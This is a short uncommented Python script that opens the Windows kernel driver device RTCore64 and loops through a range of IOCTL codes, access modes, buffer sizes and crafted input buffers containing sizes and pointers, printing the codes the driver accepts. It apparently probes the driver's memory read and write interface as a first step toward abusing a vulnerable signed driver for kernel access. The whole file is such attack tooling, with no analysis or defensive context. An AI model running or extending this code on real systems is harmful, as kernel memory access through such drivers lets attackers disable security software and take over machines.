import ctypes, ctypes.wintypes as wt, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.CreateFileW.restype = wt.HANDLE
k32.VirtualAlloc.restype = ctypes.c_void_p
k32.VirtualAlloc.argtypes = [ctypes.c_void_p, ctypes.c_size_t, wt.DWORD, wt.DWORD]
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
va = k32.VirtualAlloc(None, 0x10000, 0x3000, 4)
print("dev", h, "base", hex(va or 0))
def go(code, insz, outsz, kind):
    buf = (ctypes.c_ubyte * 0x1000)()
    if kind == 0:
        struct.pack_into("<Q", buf, 0x00, 0x1000)
        struct.pack_into("<I", buf, 0x08, 4)
    else:
        struct.pack_into("<Q", buf, 0x00, 0x1000)
        struct.pack_into("<Q", buf, 0x08, ctypes.addressof(buf) + 0x100)
        struct.pack_into("<I", buf, 0x10, 4)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, code, buf, insz, buf, outsz, ctypes.byref(out), None)
    return ok, ctypes.get_last_error(), bytes(buf[:0x30]).hex()
for base in (0x80002000, 0x80002004, 0x80002008, 0x80002040, 0x80002048, 0x8000204C):
    for m in (0, 1, 2, 3):
        code = (base & ~3) | m
        for insz, outsz in ((0x30, 0x30), (0x18, 0x18)):
            for kind in (0, 1):
                ok, err, d = go(code, insz, outsz, kind)
                if ok or err != 87:
                    print(hex(code), "in%#x out%#x k%d ->" % (insz, outsz, kind), ok, err, d if ok else "")
